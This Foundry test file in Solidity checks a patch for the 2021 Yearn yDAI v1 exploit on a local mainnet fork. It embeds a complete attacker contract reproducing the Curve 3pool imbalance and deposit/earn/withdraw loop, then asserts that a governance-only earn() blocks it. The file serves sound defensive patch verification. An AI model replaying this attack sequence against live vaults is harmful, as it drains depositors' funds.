// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.7.0 <0.9.0;

import "forge-std/Test.sol";

// Patch verification for the Yearn yDAI v1 exploit (Feb 2021).
//
// The fix (patch/fix.diff): yVault.earn() starts with
//   require(msg.sender == governance, "!governance");
// so an outsider can no longer push the vault's DAI into the Curve-3pool strategy right
// after imbalancing the pool. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/yVault.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2021-02-Yearn_ydai_exp --match-path test/Yearn_ydai_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ICurve3 {
    function add_liquidity(uint256[3] memory amounts, uint256 min_mint_amount) external;
    function remove_liquidity_imbalance(uint256[3] memory amounts, uint256 max_burn_amount) external;
}

interface IYVault {
    function balanceOf(address) external view returns (uint256);
    function deposit(uint256 _amount) external;
    function earn() external;
    function withdrawAll() external;
    function balance() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function governance() external view returns (address);
    function min() external view returns (uint256);
    function controller() external view returns (address);
    function getPricePerFullShare() external view returns (uint256);
}

interface IController {
    function balanceOf(address) external view returns (uint256);
}

address constant DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant CRV3 = 0x6c3F90f043a72FA612cbac8115EE7e52BDe6E490;
IYVault constant YDAI = IYVault(0xACd43E627e64355f1861cEC6d3a6688B31a6F952);
ICurve3 constant CURVE = ICurve3(0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7);

/// The DeFiHackLabs attack from test/Yearn_ydai_exp.sol (same constants, same calls),
/// moved into its own contract so it can run against both versions.
contract YearnYdaiAttacker {
    uint256 constant max_3crv_amount = 300_000_000_000_000_000_000_000_000;
    uint256 constant remove_usdt_amt = 167_473_454_967_245;
    uint256 constant remove_usdt_amt_final_round = 167_288_317_922_857;
    uint256 constant init_add_dai_amt = 37_972_761_178_915_525_047_091_200;
    uint256 constant init_add_usdc_amt = 133_000_000_000_000;
    uint256[5] earn_amt = [
        105_469_871_996_916_702_826_725_376,
        104_706_920_396_703_142_299_856_646,
        103_948_014_417_774_019_565_578_888,
        103_192_919_800_803_744_390_557_088,
        102_441_640_504_232_413_679_923_590
    ];

    function run() external {
        IERC20Min(DAI).approve(address(YDAI), type(uint256).max);
        // USDT's approve returns nothing; call it low-level like TransferHelper.safeApprove.
        (bool ok,) = USDT.call(abi.encodeWithSelector(0x095ea7b3, address(CURVE), type(uint256).max));
        require(ok, "usdt approve");
        IERC20Min(DAI).approve(address(CURVE), type(uint256).max);
        IERC20Min(USDC).approve(address(CURVE), type(uint256).max);

        uint256 daiBefore = IERC20Min(DAI).balanceOf(address(this));
        uint256 usdcBefore = IERC20Min(USDC).balanceOf(address(this));

        CURVE.add_liquidity([init_add_dai_amt, init_add_usdc_amt, 0], 0);
        for (uint256 i = 0; i < 5; i++) {
            CURVE.remove_liquidity_imbalance([0, 0, remove_usdt_amt], max_3crv_amount);
            YDAI.deposit(earn_amt[i]);
            YDAI.earn();
            CURVE.add_liquidity([0, 0, i != 4 ? remove_usdt_amt : remove_usdt_amt_final_round], 0);
            YDAI.withdrawAll();
        }
        uint256 daiDiff = daiBefore - IERC20Min(DAI).balanceOf(address(this));
        CURVE.remove_liquidity_imbalance([daiDiff + 1, init_add_usdc_amt + 1, 0], max_3crv_amount);
        require(IERC20Min(DAI).balanceOf(address(this)) == daiBefore + 1, "dai not restored");
        require(IERC20Min(USDC).balanceOf(address(this)) == usdcBefore + 1, "usdc not restored");
    }
}

contract YearnYdaiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xacd43e627e64355f1861cec6d3a6688b31a6f952.hex";
    uint256 constant SEED_DAI = 37_972_761_178_915_525_047_091_200 + 105_469_871_996_916_702_826_725_376;
    uint256 constant SEED_USDC = 133_000_000_000_000;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 11_792_183);
        vm.label(address(YDAI), "yDAI");
        vm.label(address(CURVE), "Curve3pool");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(YDAI), code);
    }

    function _newAttacker() internal returns (YearnYdaiAttacker attacker) {
        attacker = new YearnYdaiAttacker();
        deal(DAI, address(attacker), SEED_DAI);
        deal(USDC, address(attacker), SEED_USDC);
    }

    /// Control: on the original code the attack nets 3Crv + USDT and the vault's
    /// depositors lose (price per share falls).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 ppsBefore = YDAI.getPricePerFullShare();
        uint256 balBefore = YDAI.balance();
        YearnYdaiAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit3crv = IERC20Min(CRV3).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker 3Crv profit", profit3crv, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", IERC20Min(USDT).balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: vault balance() before", balBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault balance() after", YDAI.balance(), 18);
        emit log_named_decimal_uint("vulnerable: price per share before", ppsBefore, 18);
        emit log_named_decimal_uint("vulnerable: price per share after", YDAI.getPricePerFullShare(), 18);
        assertGt(profit3crv, 300_000e18, "attacker should profit");
        assertLt(YDAI.getPricePerFullShare(), ppsBefore, "depositors should lose");
    }

    /// Patched: the same attack reverts at earn() and leaves the vault untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 ppsBefore = YDAI.getPricePerFullShare();
        uint256 balBefore = YDAI.balance();
        YearnYdaiAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("!governance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker 3Crv", IERC20Min(CRV3).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: vault balance() after", YDAI.balance(), 18);
        assertEq(IERC20Min(CRV3).balanceOf(address(attacker)), 0, "no 3Crv for the attacker");
        assertEq(IERC20Min(USDT).balanceOf(address(attacker)), 0, "no USDT for the attacker");
        assertEq(IERC20Min(DAI).balanceOf(address(attacker)), SEED_DAI, "attacker DAI unchanged");
        assertEq(YDAI.balance(), balBefore, "vault assets unchanged");
        assertEq(YDAI.getPricePerFullShare(), ppsBefore, "price per share unchanged");
    }

    /// Patched: users still deposit and withdraw, governance can still run earn(),
    /// and only outsiders are refused.
    function test_patched_depositEarnWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000_000e18;
        deal(DAI, alice, amount);

        vm.startPrank(alice);
        IERC20Min(DAI).approve(address(YDAI), amount);
        YDAI.deposit(amount);
        assertGt(YDAI.balanceOf(alice), 0, "alice got shares");
        vm.expectRevert(bytes("!governance"));
        YDAI.earn();
        vm.stopPrank();

        IController ctl = IController(YDAI.controller());
        uint256 stratBefore = ctl.balanceOf(DAI);
        uint256 onHandBefore = IERC20Min(DAI).balanceOf(address(YDAI));
        vm.prank(YDAI.governance());
        YDAI.earn();
        uint256 onHandAfter = IERC20Min(DAI).balanceOf(address(YDAI));
        emit log_named_decimal_uint("governance earn(): DAI moved to strategy", onHandBefore - onHandAfter, 18);
        emit log_named_decimal_uint("strategy balance before", stratBefore, 18);
        emit log_named_decimal_uint("strategy balance after", ctl.balanceOf(DAI), 18);
        assertEq(onHandAfter, onHandBefore - (onHandBefore * YDAI.min()) / 10000, "earn() ships available() to the strategy");
        assertGt(ctl.balanceOf(DAI), stratBefore, "strategy received the DAI");

        vm.prank(alice);
        YDAI.withdrawAll();
        uint256 back = IERC20Min(DAI).balanceOf(alice);
        emit log_named_decimal_uint("alice DAI back after withdrawAll", back, 18);
        assertEq(YDAI.balanceOf(alice), 0, "shares burned");
        assertGe(back, (amount * 99) / 100, "alice gets her deposit back (minus Curve slippage)");
    }
}
